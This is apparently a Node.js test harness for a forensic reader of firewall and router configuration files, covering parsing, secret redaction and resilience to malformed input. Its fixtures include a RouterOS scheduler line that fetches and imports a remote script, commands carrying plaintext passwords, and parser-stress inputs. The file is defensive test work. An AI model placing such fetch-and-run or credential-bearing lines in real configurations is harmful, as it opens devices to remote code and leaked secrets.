// Runs docs/evidence/device.js in Node on made-up files and prints what it read, as JSON.
// tests/test_evidence_device.py reads it. Every name, number and address here is made up.
// Usage: node evidence_device.js <repo> read      every format, telling and ordinary, whole and in pieces
//        node evidence_device.js <repo> look      what is shown when a file is opened
//        node evidence_device.js <repo> damaged   cut short, scrambled and hostile files: nothing may hang or crash
//        node evidence_device.js <repo> large     a 40 MB show tech-support, pushed in pieces
const path = require("path");
const [root, what] = process.argv.slice(2);
if (+process.versions.node.split(".")[0] < 20) process.exit(3);
global.window = {};
require(path.resolve(root, "docs", "evidence", "device.js"));
require(path.resolve(root, "docs", "evidence", "device.make.js"));
// As the worker gets them: from their text alone.
const R = new Function("return (" + window.TRAWL_READERS.device.toString() + ")()")();
const M = new Function("return (" + window.TRAWL_MAKERS.device.toString() + ")()")();

const enc = (s) => new TextEncoder().encode(s);
const where = (name, folder) => ({ path: (folder ? folder.replace(/\\/g, "/") + "/" : "") + name, folder: folder || "", name, size: 0, user: "", created: 0, modified: 0 });
const SECRET = "S3CR3T-NEVER-SHOWN";
// [the maker, the file's name]
const KINDS = {
  fortigate: ["fortigate", "FW_backup.conf"], tac: ["tacReport", "tac_report.txt"], cisco: ["ciscoConfig", "router.cfg"], asa: ["asaConfig", "asa.txt"],
  showtech: ["showTech", "show-tech.txt"], sonicexp: ["sonicExp", "sonicwall.exp"], tsr: ["sonicTsr", "techsupport.wri"], sophos: ["sophos", "Entities.xml"],
  watchguard: ["watchguard", "firebox.xml"], paloalto: ["paloalto", "running-config.xml"], panlog: ["panLog", "gpsvc.log"], pfsense: ["pfsense", "config.xml"], routeros: ["routeros", "export.rsc"],
  junos: ["junos", "srx.conf"], edgeos: ["edgeos", "config.boot"], unifi: ["unifiJson", "config.gateway.json"], gaia: ["gaia", "clish.txt"], zyxel: ["zyxel", "startup-config.conf"], panset: ["panSet", "pa.txt"],
  nxos: ["nxos", "nexus.txt"], aoscx: ["aoscx", "cx.txt"], aoss: ["aoss", "aoss.cfg"], comware: ["comware", "startup.cfg"], netgear: ["netgear", "netgear.cfg"], tplink: ["tplink", "tplink.cfg"],
  pfinfo: ["pfinfo", "Product-Info.txt"], iosversion: ["iosVersion", "show-version.txt"], ftdversion: ["ftdVersion", "sfcli.output"], ftd: ["ftdConfig", "lina.txt"],
};
const make = (kind, bad) => enc(M[KINDS[kind][0]]({ bad, secret: SECRET }));
const read = (bytes, name) => R.read(bytes, where(name));
function pieces(bytes, name, size) {
  const one = R.open(where(name));
  for (let at = 0; at < bytes.length; at += size) one.push(bytes.subarray(at, at + size));
  return one.end();
}
const out = {};

if (what === "read") {
  for (const kind of Object.keys(KINDS)) {
    const name = KINDS[kind][1];
    for (const bad of [true, false]) {
      const bytes = make(kind, bad);
      const got = read(bytes, name);
      out[kind + (bad ? ".bad" : ".ok")] = { got, same: JSON.stringify(got) === JSON.stringify(pieces(bytes, name, 7)) && JSON.stringify(got) === JSON.stringify(pieces(bytes, name, 70000)), mine: R.mine(bytes.subarray(0, 65536)) };
    }
  }
  // The same settings with Windows' line ends and in UTF-16.
  const forti = M.fortigate({ bad: true, secret: SECRET });
  out.windows = read(enc(forti.replace(/\n/g, "\r\n")), "a.conf");
  out.utf16 = read(new Uint8Array(Buffer.from("\ufeff" + forti, "utf16le")), "a.conf");
  out.plain = read(enc(Buffer.from(M.sonicExp({ bad: true, secret: SECRET }).replace(/&+$/, ""), "base64").toString().replace(/&/g, "\n&")), "s.txt");
  out.opnsense = read(enc(M.pfsense({ bad: true, secret: SECRET, brand: "opnsense" })), "config.xml");
  out.versions = {};
  for (const v of ["10.2.9", "10.2.9-h1", "10.2.8-h2", "10.2.8-h3", "11.1.2-h3", "11.1.2", "10.1.4", "11.2.0"]) out.versions[v] = read(enc(M.panSystem({ version: v })), "techsupport_1.txt").lists[0].rows[0].note;
  out.forti = {};
  for (const v of ["6.4.14", "7.0.6", "7.0.16", "7.0.17", "7.2.1", "7.2.2", "7.4.3"]) out.forti[v] = read(enc(M.fortigate({ version: v })), "a.conf").lists.find((l) => l.title === "Firmware version").rows.filter((r) => r.note).length;
  out.others = ["", "hello\n", "<?xml version=\"1.0\"?>\n<config><a/></config>", "version 1.2\nhostname x\n", "<profile><name>x</name></profile>", "QUJDREVGRw==".repeat(20), "{\"a\":1}", "# by hand\n/ip address\n", "2026-03-12 10:00:00 ALLOW TCP 192.0.2.1 192.0.2.2 1 2", "date=2026-03-01 time=04:10:00 type=\"traffic\" srcip=192.0.2.1",
    "Device ID: other\nVersion :\nCisco IOS Software, C2960 Software, Version 15.0(2)SE, RELEASE\nCopyright (c) Cisco\n", "<189>Mar 12 10:00:00 r1 %SYS-5-RESTART: System restarted --\nCisco IOS Software, Version 15.4(3)\nCompiled today\n",
    "Product Name: Widget\nSerial: 1\nfirmware version: 1.2\n", "version 7.1.070\nsysname x\n"]
    .map((s) => ({ s, mine: s ? R.mine(enc(s)) : R.mine(new Uint8Array(0)), read: read(enc(s), "x.txt") }));
  out.knows = ["running-config.xml", "opt\\pancfg\\mgmt\\saved-configs\\running-config.xml", "var\\log\\pan\\gpsvc.log", "tmp\\cli\\techsupport_1.txt", "c\\windows\\system32\\config.xml", "gpsvc.log", "c\\users\\a\\export.rsc", "x\\entities.xml"].map((p) => [p, R.knows(p)]);
  out.bundle = [
    ["log/access_server.log", "log/csc.log", "log/applog.log", "log/sslvpn.log"], ["log\\csc.log", "log\\applog.log"], ["opt/pancfg/mgmt/saved-configs/running-config.xml", "var/log/pan/ms.log"],
    ["var/log/applog.log"], ["c/windows/csc.log", "c/x.txt"], [],
  ].map((names) => R.bundle(names));
}

if (what === "look") {
  for (const kind of Object.keys(KINDS)) {
    const name = KINDS[kind][1], shown = R.look(make(kind, true), where(name));
    if (!shown) { out[kind] = null; continue; }
    const all = shown.view({ limit: 1000 }), found = shown.view({ q: "a", limit: 1000 });
    out[kind] = { title: all.title, text: all.text + JSON.stringify(all.rows) + JSON.stringify(found.rows), total: found.total, notes: all.notes };
  }
  out.none = R.look(enc("hello\n"), where("a.txt"));
  out.odd = [
    "set psksecret ENC X1SECRET", "set private-key X2SECRET", "set community X3SECRET", "snmp-server community X4SECRET RW", " key 7 X5SECRET", "enable secret 5 $1$ab$X6SECRET",
    "username a password 0 X7SECRET", "  wpa-psk ascii 7 X8SECRET", "crypto isakmp key X9SECRET address 203.0.113.5", "copy ftp://u:X10SECRET@203.0.113.5/a b", "password=\"X11SECRET with space\" name=a",
    "set password \"X12SECRET\"", "<phash>X13SECRET</phash>", "set auth-pwd ENC X14SECRET", " pre-shared-key X15SECRET", "ppp chap password 7 X16SECRET", "add secret=X17SECRET", "token: X18SECRET",
    "snmp host 10.0.0.9 enable version 2c \"X19SECRET\"", "snmp-agent target-host trap address udp-domain 10.0.0.9 params securityname X20SECRET v2c", " vrrp vrid 1 authentication-mode simple plain X21SECRET",
    "    authentication text X22SECRET", "snmpv3 user \"a\" auth sha \"X23SECRET\" priv aes \"X24SECRET\"", "radius-server encrypted-key \"X25SECRETkey=\"",
  ].map((s) => R.hide(s));
}

if (what === "damaged") {
  let ran = 0, threw = [];
  const began = Date.now();
  let seed = 7;
  const random = (n) => (seed = (seed * 16807) % 2147483647) % n;
  const hostile = [
    "#config-version=FGT60F-7.0.1-FW-build1-1\n" + "config a\n".repeat(20000), "#config-version=FGT60F-7.0.1-FW-build1-1\nconfig system admin\nedit \"a\nset password \"" + "x\n".repeat(30000),
    "<pfsense>" + "<a>".repeat(50000), "<pfsense>" + "<".repeat(100000), "<Configuration APIVersion=\"1\">" + "&#999999999;".repeat(1000), "# x by RouterOS 7.1\n" + "add a=\\\n".repeat(50000),
    "ASA Version 9.1\n" + " ".repeat(2000000) + "x", "ASA Version 9.1\nhostname " + "a".repeat(3000000), "buildNum=1&" + "%".repeat(100000), "------------------ show version ------------------\nCisco\n" + "-".repeat(500000),
    "#config-version=FGT60F-7.0.1-FW-build1-1\n" + "\0".repeat(100000),
  ];
  const all = Object.keys(KINDS).flatMap((kind) => {
    const good = make(kind, true), name = KINDS[kind][1], some = [];
    for (let i = 1; i < 12; i++) some.push([good.subarray(0, Math.floor(good.length * i / 12)), name]);
    for (let i = 0; i < 12; i++) { const b = good.slice(); for (let j = 0; j < 40; j++) b[random(b.length)] = random(256); some.push([b, name]); }
    return some;
  }).concat(hostile.map((s) => [enc(s), "x.txt"]));
  for (const [bytes, name] of all) {
    for (const go of [() => read(bytes, name), () => { const v = R.look(bytes, where(name)); if (v) v.view({ q: "set" }); R.mine(bytes.subarray(0, 65536)); }]) {
      ran++;
      try { JSON.stringify(go() || null); } catch (e) { if (!(e instanceof Error) || e.constructor !== Error || !/^[A-Z].*\.$/.test(e.message)) threw.push(String(e && e.stack).slice(0, 300)); }
    }
  }
  Object.assign(out, { ran, threw: threw.slice(0, 5), seconds: (Date.now() - began) / 1000 });
}

if (what === "large") {
  const head = enc(M.showTech({ bad: true })), filler = enc(("------------------ show interfaces ------------------\n" + "  5 minute input rate 1000 bits/sec, 1 packets/sec from 192.0.2.9\n".repeat(16000)));
  const one = R.open(where("show-tech.txt")), began = Date.now();
  one.push(head);
  let size = head.length;
  while (size < 40 * 1024 ** 2) { one.push(filler); size += filler.length; }
  const got = one.end();
  Object.assign(out, { size, seconds: (Date.now() - began) / 1000, events: got.events.length, lists: got.lists.length });
}

if (what === "fixes") {
  const rows = (s, name) => (read(enc(s), name).lists || []).flatMap((l) => l.rows);
  const noted = (s, name) => rows(s, name).filter((r) => r.note).map((r) => r.text);
  const off = (s, name) => rows(s, name).filter((r) => r.text.includes("switched off")).map((r) => [r.text, r.note]);
  const lines = [
    "curl -u backup:Hunter2pw https://files.example.com/up", "curl --user=backup:Hunter2pw ftp://example.com/", "curl -ubackup:Hunter2pw https://example.com/", "curl -u \"backup:Hunter2 pw\" https://example.com/",
    "curl --proxy-user backup:Hunter2pw https://example.com/", "wget --password Hunter2pw https://example.com/", "curl backup:Hunter2pw@files.example.com/a", "sshpass -p Hunter2pw ssh backup@192.0.2.5",
    "mysqldump -u root -pHunter2pw db", "plink -batch -pw Hunter2pw backup@192.0.2.5", "ftpput -u backup -p Hunter2pw 192.0.2.5 a b", "lftp -u backup,Hunter2pw 192.0.2.5", "smbclient //192.0.2.5/share Hunter2pw -U backup",
    "smbclient -U backup%Hunter2pw //192.0.2.5/share", "echo Hunter2pw | sudo -S true", "zip -P Hunter2pw a.zip b", "execute backup config ftp fw.conf 192.0.2.5 backup Hunter2pw",
    "execute backup full-config sftp fw.conf 192.0.2.5:22 backup Hunter2pw", "execute backup config tftp fw.conf 192.0.2.5 Hunter2pw",
  ];
  out.shown = lines.filter((l) => R.hide(l).includes("Hunter2"));
  const plain = ["curl -o /var/log/a.txt https://example.com/a", "execute backup config tftp fw.conf 192.0.2.5", "scp backup@example.com:/var/a .", "mail to mailto:someone@example.com", "tar -cf a.tar -C /etc ."];
  out.changed = plain.filter((l) => R.hide(l) !== l);

  const policy = (name) => `security policies from-zone untrust to-zone trust policy ${name}`;
  const rule = (name) => ["match source-address any", "match destination-address any", "match application any", "then permit"].map((x) => `set ${policy(name)} ${x}`);
  const set = ["set version 21.4R1.12", "set system host-name fw1", ...rule("old"), `deactivate ${policy("old")}`, ...rule("live"), ...rule("part"), `deactivate ${policy("part")} match source-address any`].join("\n") + "\n";
  out.junos = [noted(set, "srx.conf"), off(set, "srx.conf")];
  const brace = (mark) => `system {\n    host-name fw1;\n}\nsecurity {\n    policies {\n        from-zone untrust to-zone trust {\n            ${mark}policy old {\n                match {\n                    source-address any;\n                    destination-address any;\n                    application any;\n                }\n                then {\n                    permit;\n                }\n            }\n        }\n    }\n}\n`;
  out.braces = [noted(brace("inactive: "), "srx.conf").length, off(brace("inactive: "), "srx.conf").length, noted(brace(""), "srx.conf").length];

  const tik = (way) => `# jan/02/2026 10:00:00 by RouterOS 7.14\n/ip firewall filter\nadd action=accept chain=input dst-port=8291 in-interface-list=${way} protocol=tcp\n`;
  out.tik = ["!WAN", "LAN", "WAN", "!LAN"].map((w) => noted(tik(w), "export.rsc").filter((t) => t.includes("8291")).length);
  const script = "# jan/02/2026 10:00:00 by RouterOS 7.14\n/system scheduler\nadd disabled=yes name=old on-event=\"/tool fetch url=http://192.0.2.9/a; /import a\"\n";
  out.tikOff = off(script, "export.rsc");

  const forti = "#config-version=FGT60F-7.4.3-FW-build2573-240201:opmode=0:vdom=0:user=admin\nconfig firewall vip\n edit \"old\"\n  set extip 198.51.100.4\n  set mappedip \"192.0.2.5\"\n  set portforward enable\n  set extport 3389\n  set mappedport 3389\n  set status disable\n next\nend\n";
  out.vip = off(forti, "fw.conf");
  const cron = (command) => `<?xml version="1.0"?>\n<pfsense><version>23.3</version><system><hostname>fw</hostname></system><cron><item><command>${command}</command></item></cron></pfsense>`;
  out.lock = [noted(cron("/usr/local/bin/flock -n /tmp/a.lock /usr/local/sbin/job"), "config.xml").length, noted(cron("/usr/local/bin/flock -n /var/run/a.lock /tmp/job"), "config.xml").length];

  out.sonic = {};
  for (const v of ["5.9.2.14-12o", "5.9.2.14-13o", "6.5.4.4-44n", "6.5.4.14-109n", "6.5.4.15-116n", "7.0.1-5035", "7.0.1-5036", "7.1.2-7019"])
    out.sonic[v] = read(enc(`buildNum=${v}&shortProdName=TZ400&firewallName=x&serialNumber=ABCDEF123456`), "s.exp").lists.find((l) => l.title === "Firmware version").rows.filter((r) => r.note).length;
}

const text = JSON.stringify(out);
process.stdout.write(text, () => process.exit(0));
